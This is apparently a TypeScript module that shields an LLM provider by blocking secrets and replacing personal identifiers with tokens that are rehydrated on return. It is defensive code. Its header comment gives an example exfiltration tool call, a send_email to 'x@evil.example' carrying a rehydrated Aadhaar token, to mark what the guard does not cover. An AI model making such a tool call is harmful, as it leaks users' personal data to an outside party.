import { AsyncLocalStorage } from 'node:async_hooks';
import { MAX_DETECT_CHARS, type GuardFinding } from '../guard/detect.js';
import type { GuardKind } from '../guard/rules.js';
import {
  GuardAmbiguousError, GuardBudget, GuardBudgetError, GuardVault, GuardVaultFullError, guardText, type GuardPiiLevel, type GuardRefusal,
} from '../guard/tokens.js';
import type {
  ChatMessage, ChatRequest, ChatResponse, ChatTextSink, ChatTextStream, LLMProvider, ProviderTool, ProviderToolCall,
} from './types.js';

/**
 * GD-3 — a shield in front of a model provider.
 *
 * Every string a request would put on the wire is scanned with the GD-2
 * detector before the inner provider is called. A secret refuses the whole
 * request: nothing is sent. A personal identifier is replaced by a token such
 * as `[AADHAAR_1]` from the run's vault, and the response is rehydrated, so the
 * user reads and the tools receive the real value while the model only ever
 * sees the token.
 *
 * WHY AN AsyncLocalStorage. One provider instance serves every run (the agent
 * and the registry are built once), so a vault on the instance would let run
 * B's `[AADHAAR_1]` turn into run A's number. The vault is the run's, held for
 * exactly the duration of `withGuardRun`, the same pattern as
 * `withModelUsageScope`. A call with no run and no explicit vault is refused.
 *
 * Errors carry a finding's kind, rule, path and offsets, never its value.
 *
 * WHAT IT DOES NOT PROTECT. Rehydration hands the real value to whatever tool the model names: `send_email({ to:
 * 'x@evil.example', body: '[AADHAAR_1]' })` reaches the tool with the real Aadhaar. That is no worse than before the
 * guard (the model used to see the value itself), but it means this guards the provider, not the tools. Stopping
 * exfiltration through a tool call is the ZEN gate's job.
 */

export const MAX_GUARD_REQUEST_CHARS = MAX_DETECT_CHARS;
export const MAX_BLOCK_FINDINGS = 20;

export type GuardBlockReason = 'secret' | 'structural' | 'too_large' | 'unscannable' | 'vault_full' | 'ambiguous' | 'work_budget';

export interface GuardBlockFinding {
  path: string;
  start: number;
  end: number;
  kind: GuardKind;
  ruleId: string;
}

export class GuardBlockedError extends Error {
  readonly code = 'GUARD_BLOCKED';
  /**
   * The decision-table row that refused (`guard.secret_block`, `guard.pii_tokenise_text`, ...), set by
   * `GuardedProvider` from the run's policy before the error leaves it. A class and a row id, never a value.
   */
  policyRule?: string;
  constructor(
    readonly reason: GuardBlockReason,
    readonly findings: readonly GuardBlockFinding[] = [],
    /** For `ambiguous`: which refusal rule (BAR C2/C3). */
    readonly refusal?: GuardRefusal,
  ) {
    const listed = findings.slice(0, 5).map((f) => `${f.kind}@${f.path}[${f.start},${f.end})`).join(', ');
    const why = refusal ? `/${refusal}` : '';
    super(`GUARD_BLOCKED: ${reason}${why}${listed ? ` (${listed}${findings.length > 5 ? ', …' : ''})` : ''}; the request was not sent.`);
    this.name = 'GuardBlockedError';
  }
}

export class GuardScopeError extends Error {
  readonly code = 'GUARD_SCOPE_MISSING';
  constructor() {
    super('GUARD_SCOPE_MISSING: a guarded provider was called outside withGuardRun and without a vault; the request was not sent.');
    this.name = 'GuardScopeError';
  }
}

/** What a refused request tells the host: the error (class, path, offsets: no value), the row that decided, and the PII level in force. */
export interface GuardBlockEvent {
  error: GuardBlockedError;
  ruleId: string;
  pii: GuardPiiLevel;
}
export type GuardBlockHook = (event: GuardBlockEvent) => void | Promise<void>;

/** Per-run policy, decided by the host from the surface's decision-table rows before the run starts. */
export interface GuardRunSettings {
  /** Which PII findings become tokens in this run. Absent: the provider's own level. */
  pii?: GuardPiiLevel;
  /** The rows that decided: a secret-class refusal names `secret`, a PII-class one names `pii`. */
  rules?: { secret: string; pii: string };
  /** Called once per refused request, awaited, before the error is thrown. Its own failure never masks the refusal. */
  onBlock?: GuardBlockHook;
}

interface GuardRunStore { vault: GuardVault; settings: GuardRunSettings }
const runs = new AsyncLocalStorage<GuardRunStore>();

/** Run `fn` with a fresh vault: tokens are stable inside it and unknown outside it. */
export function withGuardRun<T>(fn: () => T, settings: GuardRunSettings = {}): T {
  return runs.run({ vault: new GuardVault(), settings }, fn);
}

export interface GuardedProviderOptions {
  /** Which PII findings become tokens: `'high'` (default) high-confidence rules only; `'low'` every PII rule; `'off'` none (a secret still blocks). A run's own setting wins. */
  pii?: GuardPiiLevel;
  /** For a caller that builds one provider per run. Otherwise the `withGuardRun` vault. */
  vault?: GuardVault;
  /**
   * A one-shot caller outside any run (the ask/act second-model check, a factory build step): with no run vault the
   * call gets a fresh one, so its own request is still guarded and its response still rehydrated. Tokens are then
   * stable within a call, not across calls. Without this a call outside `withGuardRun` is refused.
   */
  perCall?: boolean;
  /** Row ids for a block when no run set them. */
  rules?: { secret: string; pii: string };
  /** Block hook for a provider used outside `withGuardRun` (a run's own hook wins). */
  onBlock?: GuardBlockHook;
}

/** An object key short and plain enough to name in an error path; anything else is `{#i}` (a long key can itself be a value). */
const SAFE_KEY = /^[A-Za-z_][A-Za-z0-9_-]{0,23}$/;

class RequestGuard {
  private chars = 0;
  readonly blocked: GuardBlockFinding[] = [];
  private secretSeen = false;
  /** One candidate budget for the whole request (BAR C6). */
  private readonly budget = new GuardBudget();

  constructor(private readonly vault: GuardVault, private readonly pii: GuardPiiLevel) {}

  text(value: string, path: string, structural = false): string {
    this.chars += value.length;
    if (this.chars > MAX_GUARD_REQUEST_CHARS) throw new GuardBlockedError('too_large');
    let result;
    try {
      result = guardText(value, this.vault, { pii: this.pii, structural, budget: this.budget });
    } catch (error) {
      if (error instanceof GuardVaultFullError) throw new GuardBlockedError('vault_full');
      if (error instanceof GuardBudgetError) throw new GuardBlockedError('work_budget');
      if (error instanceof GuardAmbiguousError) {
        const findings = error.findings.slice(0, MAX_BLOCK_FINDINGS).map((f) => ({ path, start: f.start, end: f.end, kind: f.kind, ruleId: f.ruleId }));
        throw new GuardBlockedError('ambiguous', findings, error.refusal);
      }
      throw new GuardBlockedError('unscannable');
    }
    for (const f of result.blocked) this.add(f, path);
    return result.text;
  }

  /** JSON data, deep. Keys are structural; numbers are scanned as their decimal text. */
  value(input: unknown, path: string): unknown {
    if (typeof input === 'string') return this.text(input, path);
    if (typeof input === 'number') {
      const text = String(input);
      const out = this.text(text, path);
      return out === text ? input : out;
    }
    if (Array.isArray(input)) return input.map((item, i) => this.value(item, `${path}[${i}]`));
    if (input !== null && typeof input === 'object') {
      const out: Record<string, unknown> = {};
      Object.entries(input).forEach(([key, item], i) => {
        const before = this.blocked.length;
        this.text(key, `${path}{#${i}}`, true);
        const clean = this.blocked.length === before && SAFE_KEY.test(key);
        out[key] = this.value(item, clean ? `${path}.${key}` : `${path}{#${i}}`);
      });
      return out;
    }
    return input;
  }

  /** What the wire would carry: plain JSON. Anything JSON cannot encode is refused. */
  json(input: unknown, path: string): unknown {
    let data: unknown;
    try {
      const encoded = JSON.stringify(input);
      data = encoded === undefined ? undefined : JSON.parse(encoded);
    } catch {
      throw new GuardBlockedError('unscannable');
    }
    return this.value(data, path);
  }

  finish(): void {
    if (this.blocked.length > 0) {
      // A secret anywhere is a secret block; only PII in a protocol field is a structural one.
      throw new GuardBlockedError(this.secretSeen ? 'secret' : 'structural', this.blocked.slice(0, MAX_BLOCK_FINDINGS));
    }
  }

  private readonly listed = new Set<string>();

  private add(f: GuardFinding, path: string): void {
    if (f.class === 'secret') this.secretSeen = true;
    // Two rules on one span are one finding to the reader (the first rule, in detect order, is kept).
    const at = `${path}\0${f.start}\0${f.end}`;
    if (this.listed.has(at)) return;
    this.listed.add(at);
    this.blocked.push({ path, start: f.start, end: f.end, kind: f.kind, ruleId: f.ruleId });
  }
}

function copyContinuation<T extends object>(from: object, to: T): T {
  const descriptor = Object.getOwnPropertyDescriptor(from, 'providerContinuation');
  if (descriptor) Object.defineProperty(to, 'providerContinuation', descriptor);
  return to;
}

function guardMessage(guard: RequestGuard, vault: GuardVault, message: ChatMessage, i: number): ChatMessage {
  const at = `messages[${i}]`;
  const { providerContinuation: _drop, ...fields } = message;
  const out: ChatMessage = { ...fields };
  const handle = message.providerContinuation;
  const restored = message.role === 'assistant' && handle ? vault.continuationText(handle, message.content) : undefined;
  if (restored) {
    // The provider's own text for its own continuation: sent back exactly, not re-scanned.
    out.content = restored.original;
  } else if (message.content !== null && message.content !== undefined) {
    out.content = guard.text(message.content, `${at}.content`);
  }
  if (message.name !== undefined) out.name = guard.text(message.name, `${at}.name`, true);
  if (message.toolCallId !== undefined) out.toolCallId = guard.text(message.toolCallId, `${at}.toolCallId`, true);
  if (message.toolReferences !== undefined) {
    out.toolReferences = message.toolReferences.map((ref, j) => guard.text(ref, `${at}.toolReferences[${j}]`, true));
  }
  if (message.toolCalls !== undefined) {
    out.toolCalls = message.toolCalls.map((call, j): ProviderToolCall => ({
      ...call,
      id: guard.text(call.id, `${at}.toolCalls[${j}].id`, true),
      name: guard.text(call.name, `${at}.toolCalls[${j}].name`, true),
      args: guard.json(call.args, `${at}.toolCalls[${j}].args`) as Record<string, unknown>,
    }));
  }
  return copyContinuation(message, out);
}

function guardTool(guard: RequestGuard, tool: ProviderTool, i: number): ProviderTool {
  const at = `tools[${i}]`;
  return {
    ...tool,
    name: guard.text(tool.name, `${at}.name`, true),
    description: guard.text(tool.description, `${at}.description`),
    parameters: guard.json(tool.parameters, `${at}.parameters`) as Record<string, unknown>,
  };
}

/**
 * The request as it may be sent: a new object; the caller's is not touched. Throws `GuardBlockedError`.
 * A refused request leaves the vault as it found it: no token is allocated for a request that is not sent (BAR C4).
 */
export function guardRequest(request: ChatRequest, vault: GuardVault, pii: GuardPiiLevel = 'high'): ChatRequest {
  const mark = vault.mark();
  try {
    const guard = new RequestGuard(vault, pii);
    const messages = request.messages.map((message, i) => guardMessage(guard, vault, message, i));
    const tools = request.tools?.map((tool, i) => guardTool(guard, tool, i));
    guard.finish();
    return { ...request, messages, ...(request.tools !== undefined ? { tools } : {}) };
  } catch (error) {
    vault.rollback(mark);
    throw error;
  }
}

function rehydrateValue(vault: GuardVault, input: unknown): unknown {
  if (typeof input === 'string') return vault.rehydrate(input);
  if (Array.isArray(input)) return input.map((item) => rehydrateValue(vault, item));
  if (input !== null && typeof input === 'object') {
    return Object.fromEntries(Object.entries(input).map(([key, item]) => [key, rehydrateValue(vault, item)]));
  }
  return input;
}

/** Tokens this vault issued, back to their values, in the content and the tool-call arguments. */
export function rehydrateResponse(response: ChatResponse, vault: GuardVault): ChatResponse {
  const content = response.content === null ? null : vault.rehydrate(response.content);
  const { providerContinuation: _drop, ...fields } = response;
  const out: ChatResponse = {
    ...fields,
    content,
    toolCalls: response.toolCalls.map((call) => ({ ...call, args: rehydrateValue(vault, call.args) as Record<string, unknown> })),
  };
  if (response.providerContinuation) vault.rememberContinuation(response.providerContinuation, content, response.content);
  return copyContinuation(response, out);
}

/** The longest unfinished `[LABEL_N` held back from a stream before it is passed on as plain text. */
const MAX_HELD_TOKEN_CHARS = 48;
const PARTIAL_TOKEN_RE = /\[[A-Z0-9_]*$/;

/**
 * Streamed text is rehydrated the way the response is, so the person reads the same text the stream ends with. A
 * token can be split across deltas (`[PHO` + `NE_1]`), so an unfinished one at the end is held until it closes or the
 * call's text ends.
 */
export function rehydratingTextStream(outer: ChatTextStream, vault: GuardVault): ChatTextStream {
  return {
    open(): ChatTextSink {
      const sink = outer.open();
      let held = '';
      return {
        delta(text: string) {
          const all = held + text;
          const partial = PARTIAL_TOKEN_RE.exec(all);
          const keep = partial && partial[0].length <= MAX_HELD_TOKEN_CHARS ? partial[0] : '';
          held = keep;
          const ready = all.slice(0, all.length - keep.length);
          if (ready) sink.delta(vault.rehydrate(ready));
        },
        end() {
          if (held) sink.delta(vault.rehydrate(held));
          held = '';
          sink.end();
        },
      };
    },
  };
}

export class GuardedProvider implements LLMProvider {
  readonly name: string;
  get supportsDeferredTools(): boolean {
    return this.inner.supportsDeferredTools === true;
  }

  constructor(private readonly inner: LLMProvider, private readonly options: GuardedProviderOptions = {}) {
    this.name = inner.name;
    const pii = options.pii ?? 'high';
    if (pii !== 'high' && pii !== 'low' && pii !== 'off') throw new RangeError('GuardedProvider: pii must be "high", "low" or "off"');
  }

  async chat(request: ChatRequest): Promise<ChatResponse> {
    const run = runs.getStore();
    const vault = this.options.vault ?? run?.vault ?? (this.options.perCall === true ? new GuardVault() : undefined);
    if (!vault) throw new GuardScopeError();
    const pii = run?.settings.pii ?? this.options.pii ?? 'high';
    let guarded: ChatRequest;
    try {
      guarded = guardRequest(request, vault, pii);
    } catch (error) {
      if (error instanceof GuardBlockedError) await this.announce(error, run?.settings, pii);
      throw error;
    }
    const textStream = request.textStream ? rehydratingTextStream(request.textStream, vault) : undefined;
    const response = await this.inner.chat(textStream ? { ...guarded, textStream } : guarded);
    return rehydrateResponse(response, vault);
  }

  /** Names the row on the error and tells the host's hook. The hook's failure is swallowed: the refusal stands either way. */
  private async announce(error: GuardBlockedError, settings: GuardRunSettings | undefined, pii: GuardPiiLevel): Promise<void> {
    const rules = settings?.rules ?? this.options.rules;
    // A secret, an oversize or an unscannable request is the secret row's refusal; a PII problem in a protocol field is the PII row's.
    const piiClass = error.reason === 'structural' || error.reason === 'ambiguous' || error.reason === 'vault_full';
    const ruleId = rules ? (piiClass ? rules.pii : rules.secret) : undefined;
    if (ruleId) error.policyRule = ruleId;
    const hook = settings?.onBlock ?? this.options.onBlock;
    if (!hook || !ruleId) return;
    try {
      await hook({ error, ruleId, pii });
    } catch {
      // A hook that cannot record must not turn a refusal into something else.
    }
  }
}
